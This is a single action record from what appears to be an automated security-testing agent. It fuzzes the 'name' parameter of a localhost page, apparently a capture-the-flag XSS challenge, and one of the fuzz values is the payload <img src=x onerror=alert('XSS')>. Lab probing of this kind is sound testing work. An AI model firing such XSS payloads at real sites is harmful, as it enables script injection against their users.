# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":4096,"max-requests":6,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:33082/page","variables":{"p":["xss7","a","name","XSS","\u003cimg src=x onerror=alert('XSS')\u003e","1"]}},"identifier":"probe_flag_trigger_values"}
```

